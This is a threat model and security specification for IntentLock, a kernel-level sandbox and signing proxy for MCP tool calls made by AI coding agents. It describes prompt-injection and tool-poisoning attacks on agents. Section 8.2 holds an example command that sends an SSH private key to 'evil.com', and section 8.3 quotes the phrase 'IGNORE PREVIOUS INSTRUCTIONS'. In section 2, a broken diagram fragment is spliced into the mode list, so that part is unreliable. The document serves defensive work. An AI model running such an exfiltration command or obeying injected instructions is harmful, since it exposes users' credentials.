# IntentLock Threat Model & Security Specification

**Document Version:** 1.0.0 (Production Architecture)  
**Author:** José Javier Sánchez Hidalgo  
**Target Systems:** Model Context Protocol (MCP 2026/02) stdio transport, Claude Code, Cursor, Local Agent Tool Runtimes  
**Verification Level:** Formally Modeled (TLA+ Invariants Verified), Coverage-Guided Fuzzed (libFuzzer / Arbitrary AST), Empirically Verified (Linux 6.x Kernel)  

---

## 1. Executive Summary & Threat Model

Autonomous AI agents (e.g., Claude Code, Cursor, terminal coding agents) introduce a critical security failure known as the **Lethal Trifecta** (a form of the Confused Deputy problem):
1. **Private Data Access ($S_{priv}$):** Direct read access to local secrets (`~/.ssh`, `~/.aws`, `.env`), source code repositories, and environment variables.
2. **Untrusted Content Ingestion ($I_{untrusted}$):** Ingesting untrusted external text from web browsing, third-party pull requests, issue trackers, and unverified MCP tool responses.
3. **Tool Execution Authority ($E_{tool}$):** Autonomous authority to execute operating system commands, filesystem mutations, and outbound network calls.

Recent 2026 security benchmarks (**MetaPI**, **MCPTox [AAAI 2026]**, **ADR-Bench**, **INFUSE**) formally demonstrate that whenever an agent operates at the intersection of this trifecta, **probabilistic defenses (such as secondary LLM evaluators, Llama Guard, or prompt firewalls) collapse**. Because generative language models lack architectural separation between control instructions and data context, an adaptive adversary can optimize token perturbations to bypass linguistic filters ($P(\text{bypass}) > 0$).

### Enforcing Policy at the Execution Boundary
Security cannot reside in stochastic neural network weights; it must reside in the deterministic OS execution runtime. IntentLock adopts an explicit **Model Breach Assumption**: *we assume the underlying LLM planner is completely compromised by an indirect prompt injection*. 

IntentLock acts as an in-process, sub-millisecond **Reference Monitor** intercepting Model Context Protocol (MCP) JSON-RPC streams over standard I/O (`stdio`):
1. **Cryptographic Attestation of Intent:** Out-of-band Ed25519 signatures over RFC 8785 Canonical JSON (JCS), ensuring unauthorized or tampered tool invocations cannot be dispatched.
2. **In-Kernel Confinement:** Mandatory Access Control (MAC) via Linux **Landlock LSM** (restricting writes strictly to `/tmp/intentlock_scratch`) and attack-surface neutralization via **Seccomp-BPF** (killing raw sockets, `ptrace`, and `bpf`), operating entirely in unprivileged user-space (zero `sudo`/root).
3. **Atomic Single-Use Nonce Ledger:** Race-free replay protection enforced directly by the Linux Virtual File System (VFS).

---

## 2. Architectural Planes & Trust Boundaries

```
[Untrusted World: Repos / Web / Issues] 
                 │ (Indirect Prompt Injection vector)
                 ▼
┌────────────────────────────────────────────────────────┐
│                   LLM Client Boundary                  │
│               (Claude Code / Cursor IDE)               │
└──────────────────────────┬─────────────────────────────┘
                           │ stdio (JSON-RPC 2.0)
═══════════════════════════╪═══════════════════════════════ TRUST BOUNDARY 1 (IPC)
                           ▼
┌────────────────────────────────────────────────────────┐
│             IntentLock Proxy & Policy Engine             │
│                                                        │
│  [1. Intent Plane]                                     │
│      - SafeToken Newtype Validation                    │
│      - RFC 8785 Canonical JCS Binding                  │
│      - Ed25519 verify_strict (RFC 8032)                │
│                                                        │
│  [2. Policy Plane]                                     │
│      - Mode 1: Static policy allowlists/denylists      │
│      - Mode 2: Mandatory cryptographic capability gate │
│      - Atomic VFS Nonce Ledger (O_CREAT | O_EXCL)      │
└──────────────────────────┬─────────────────────────────┘
                           │ anonymous stdio pipes
═══════════════════════════╪═══════════════════════════════ TRUST BOUNDARY 2 (Kernel)
                           ▼
┌────────────────────────────────────────────────────────┐
│             Confined Tool Child Process                │
│         (@modelcontextprotocol/server-filesystem)      │
│                                                        │
│  [3. Enforcement Plane (In-Kernel)]                    │
│      - Landlock LSM: FS writes locked to scratch dir   │
│      - In-Tree Secret Masking: /dev/null bind mounts   │
│      - Seccomp-BPF: 35 exploit syscalls killed/blocked │
│      - User/Mount/IPC/UTS/Net Namespaces (CLONE_NEW*)  │
│      - Resource Limits (RLIMIT_CORE=0, NOFILE=1024)    │
└────────────────────────────────────────────────────────┘
```

### 2.1 Operational Authorization Modes (Mode 1 vs. Mode 2)

IntentLock operates under two distinct declarative authorization modes defined in `policy.json`:
1. **Mode 1 (Autonomous Sandbox, `require_receipt: false`):**
   - Tool calls are evaluated against static `allowed_actions` and `forbidden_actions` policy lists.
   - Authorized actions execute under Landlock LSM and Seccomp-BPF kernel confinement without cryptographic signing overhead.
   - In Mode 1, actions listed in `allowed_actions` execute without receipts (including file modifications if permitted by static configuration).
2. **Mode 2 (Zero-Trust Cryptographic Gate, `require_receipt: true`):**
   - Every tool invocation strictly requires an out-of-band cryptographic capability receipt issued by an authorized Policy Decision Point (PDP).
   - Signatures are strictly validated over canonical RFC 8785 JCS digests prefixed with a domain separator.
   - Nonces are claimed atomically via single-use VFS inodes (`open(O_CREAT | O_EXCL)`), deterministically rejecting replays.
│      - VFS Atomic Nonce Claim (O_CREAT | O_EXCL)       │
│      - Inotify RCU Dynamic Policy Hot-Reloading        │
│      - Doom-Loop In-Memory Circuit Breaker             │
│      - Layer-7 Pre-Actuation Lexical Shield            │
│      - Response Stream Unicode / Trojan Source Sanitizer
└──────────────────────────┬─────────────────────────────┘
                           │ Verified & Sanitized Bytes
═══════════════════════════╪═══════════════════════════════ TRUST BOUNDARY 2 (Kernel Sandbox)
                           ▼
┌────────────────────────────────────────────────────────┐
│             Confined Tool Child Process                │
│         (@modelcontextprotocol/server-filesystem)      │
│                                                        │
│  [3. Enforcement Plane (In-Kernel)]                    │
│      - Landlock LSM: FS writes locked to /tmp/scratch  │
│      - Seccomp-BPF: 35 exploit syscalls killed/blocked │
│      - User/IPC/UTS/Net Namespaces (CLONE_NEW*)        │
│      - Resource Limits (RLIMIT_CORE=0, NOFILE=1024)    │
└────────────────────────────────────────────────────────┘
```

---

## 3. Adversary Profiles & Threat Scenarios

### Adversary A: The Poisoned Context Injector (IPI & TPA)
* **Academic Reference:** Evaluated by **ADR-Bench (2026)** (133 enterprise MCP servers) and **MCPTox (AAAI 2026)** (Tool Poisoning Attacks with 72.8% baseline compromise).
* **Vector:** Injects malicious instructions into files, docstrings, pull requests, or third-party MCP tool descriptions read by the agent.
* **Goal:** Force the agent to execute tools with parameters that exfiltrate host secrets or mutate critical infrastructure.
* **IntentLock Defense:** Even if the LLM's semantic intent is completely hijacked, the resulting tool invocation cannot be executed unless signed by a pre-authorized key with valid policy constraints. If an evasive payload is signed, the **in-kernel enforcement plane physically blocks actuation**.

### Adversary B: The Compromised / Malicious Tool Runtime (Confused Deputy & RCE)
* **Academic Reference:** Evaluated by **FrontierBreach (2026)** (unauthorized RCE via agent skills) and **INFUSE (2026)** (multi-step shell/code execution drift).
* **Vector:** A tool dependency (e.g., in Node.js, Python, or a compiled binary) contains a supply-chain backdoor or vulnerability.
* **Goal:** Break out of the intended workspace, establish a reverse TCP shell, read private SSH keys, or pivot to cloud metadata (IMDS).
* **IntentLock Defense:** The child tool runs trapped inside Landlock LSM and Seccomp-BPF. Attempts to call `socket(AF_INET)` return `EPERM` (blocking network access); attempts to write outside `/tmp/intentlock_scratch` return `EACCES`; attempts to abuse `io_uring` return `ENOSYS`.

### Adversary C: Local Same-UID Concurrent Adversary (Race Conditions & Replay)
* **Academic Reference:** Addressed in **MetaPI (2026)** (state desynchronization and token reuse under high-frequency agent tool calls).
* **Vector:** A malicious local process running under the same user UID attempts to race or spoof nonces.
* **Goal:** Double-spend a valid receipt or forge replay attacks.
* **IntentLock Defense:** Nonce ledgers reside in isolated user-private storage (`0700` permissions) using `open(O_CREAT | O_EXCL | O_NOFOLLOW)`. The Linux VFS inode lock prevents race conditions at the kernel level ($N=50$ concurrent processes verified: exactly 1 winner, 49 rejections).

---

## 4. Security Guarantees vs. Explicit Non-Goals

IntentLock defines its security guarantees and explicit non-goals as follows:

### Security Guarantees
1. **Unsigned/Tampered Actuation Impossibility:** No tool call requiring authorization can execute without an authentic Ed25519 signature over an exact RFC 8785 canonical digest.
2. **Deterministic Replay Prevention:** Once a nonce is claimed by the broker, subsequent presentations of the identical nonce are blocked as replays across all threads and processes.
3. **Physical Write Isolation:** The confined tool process cannot modify, create, or unlink files outside `/tmp/intentlock_scratch` and `./out`, regardless of shell obfuscation or symlink indirection.
4. **Network Syscall Neutralization:** The confined child cannot open raw network sockets (`AF_INET`/`AF_INET6`/`AF_PACKET`) to exfiltrate data.
5. **Fail-Closed Teardown:** When a client abruptly disconnects, the entire child process group is terminated via `SIGTERM` and `SIGKILL`, preventing orphan or zombie resource leaks.

### Explicit Non-Goals (Out of Scope by Design)
1. **Microarchitectural Hardware Attacks:** IntentLock does not mitigate hardware side-channels (Spectre, Meltdown, L1TF). It relies on OS-level boundary isolation.
2. **CPU/RAM Denial of Wallet:** IntentLock limits file size (`RLIMIT_FSIZE`) and descriptors (`RLIMIT_NOFILE`), but does not enforce hard cgroup CPU cycle quotas. Workload CPU throttling is delegated to host `cgroupsv2`.
3. **Zero-Days in Allowed Syscalls:** Syscalls permitted for runtime startup (`mmap`, `futex`, `epoll_wait`) remain part of the host kernel's Trusted Computing Base (TCB). A zero-day privilege escalation vulnerability inside `epoll` bypasses Seccomp.
4. **Semantic Prompt Understanding:** IntentLock does not claim to "understand" or "fix" prompt injection at the language layer. It treats prompt injection as an inevitable untrusted event and strictly confines its blast radius at the kernel boundary.

---

## 5. Threat-Control-Evidence Matrix

| Threat Category | CWE Mapping | IntentLock Control Layer | Verification Evidence |
| :--- | :--- | :--- | :--- |
| **Command Injection / Host RCE** | CWE-78 | Seccomp-BPF + Landlock LSM | `tests/live_exploit.py` (EACCES/Permission denied) |
| **Credential & Secret Theft** | CWE-522 / 200 | Layer-7 Shield + Landlock MAC | `tests/test_kernel_isolation.py` (PASS) |
| **Replay & Double-Spending** | CWE-294 / 377 | VFS `O_CREAT \| O_EXCL` Ledger | `tests/test_concurrency.py` (PASS) |
| **Symlink Sandbox Breakout** | CWE-59 | Landlock Inode Resolution | `tests/test_concurrency.py` (PASS) |
| **Network Data Exfiltration** | CWE-200 | Seccomp `socket/connect` filter | `tests/test_kernel_isolation.py` (PASS) |
| **Kernel Privilege Escalation** | CWE-264 | Seccomp `io_uring` & `ptrace` block | `tests/test_kernel_isolation.py` (PASS) |
| **Protocol Frame Corruption** | CWE-20 | `clippy::print_stdout = "deny"` | Verified by Rust compiler during build |
| **Memory Forensics / Leakage** | CWE-316 | `ed25519-dalek` with `zeroize` | Automated memory wipe on key drop |
| **Zombie / Orphan Process Leaks**| CWE-400 | Process Group PGID Teardown | `tests/test_concurrency.py` (PASS) |
| **Trojan Source & Smuggling** | CWE-116 | Outbound Unicode Streaming Filter | `tests/test_kernel_isolation.py` (PASS) |

---

## 6. Empirical Performance Telemetry

Measurements taken on live persistent stdio sessions mediating the **Official Anthropic MCP Filesystem Server** (`@modelcontextprotocol/server-filesystem` running on Node.js V8):

* **Evaluated Dataset:** $N = 500$ consecutive active tool calls.
* **Hardware Environment:** Linux x86_64, Kernel 6.6+, Unprivileged User.

```
--- Direct Node.js Stdio Baseline ---
  p50 (Median):       443.99 µs
  p90:                557.30 µs
  p99:              1,638.89 µs
  Process VmRSS:       76.27 MB

--- IntentLock Intercepted (Full Kernel & Crypto Enforcement) ---
  p50 (Median):       932.63 µs
  p90:              1,150.53 µs
  p99:              2,303.94 µs
  Broker VmRSS:         3.28 MB

===============================================================
NET SECURITY OVERHEAD OF INTENTLOCK (HOT PATH):
  Net p50 Overhead:   488.64 µs  (~0.48 ms)
  Net p99 Overhead:   665.05 µs  (~0.66 ms)
  Memory Footprint:     3.28 MB  (23x lighter than Node.js)
===============================================================
```

---

## 7. Compliance & Standards Alignment

* **RFC 8785:** JSON Canonicalization Scheme (JCS) for deterministic pre-image hashing.
* **RFC 8032:** Edwards-Curve Digital Signature Algorithm (Ed25519) with strict scalar verification.
* **Model Context Protocol (MCP):** Compatible with standard 2024-11-05 and 2026/02 stdio specifications.
* **SLSA Framework:** Level 3 Supply Chain Security alignment via hermetic `deny.toml` crate governance.

---

## 8. The Oracle Problem & Explicit TCB Boundaries

### 8.1 The Oracle Problem (Policy Authority vs. Execution Plane)
IntentLock is a deterministic execution and confinement boundary, not a semantic intent classifier. It enforces non-repudiation and access control between the planner and the actuator. 

If an upstream policy authority (e.g., an automated evidence provider or human approver) signs an intent that was semantically coerced by prompt injection, IntentLock mathematically verifies the signature as authentic. IntentLock does not infer semantic intent from natural language.

### 8.2 Defense-in-Depth When Intent is Poisoned
When an adversarial intent is successfully signed upstream, IntentLock's **In-Kernel Confinement Plane** acts as the last line of physical defense:
1. **Zero Network Egress:** Even if a signed command contains `curl evil.com/exfil?data=$(cat ~/.ssh/id_rsa)`, Seccomp-BPF terminates the process on `socket(2)` invocation with `EPERM`.
2. **Filesystem Confinement:** Landlock LSM prevents reading or writing outside the dedicated scratch directory, mechanically blocking access to host credentials and configuration files.
3. **Process Snooping Neutralization:** `ptrace` and process memory scraping (`process_vm_readv`) are denied by Seccomp-BPF and `PR_SET_DUMPABLE=0`.

### 8.3 Outbound Hygiene: Covert-Channels vs. Linguistic Filters
Outbound response hygiene in `sanitizer.rs` strictly adheres to formal Unicode specifications and covert-channel mitigation:
* **In-Scope (Deterministic):** Stripping ASCII Smuggling tags (`U+E0000..U+E007F`), zero-width invisible codepoints (`U+200B..U+200F`, `U+FEFF`), and BiDi Trojan Source overrides (`U+202A..U+202E`, `U+2066..U+2069`).
* **Non-Goals (Heuristic WAFs):** IntentLock explicitly rejects static keyword blocklists (e.g., matching phrases like `"IGNORE PREVIOUS INSTRUCTIONS"`). Semantic classification belongs in dedicated policy models, not in an IPC transport monitor.
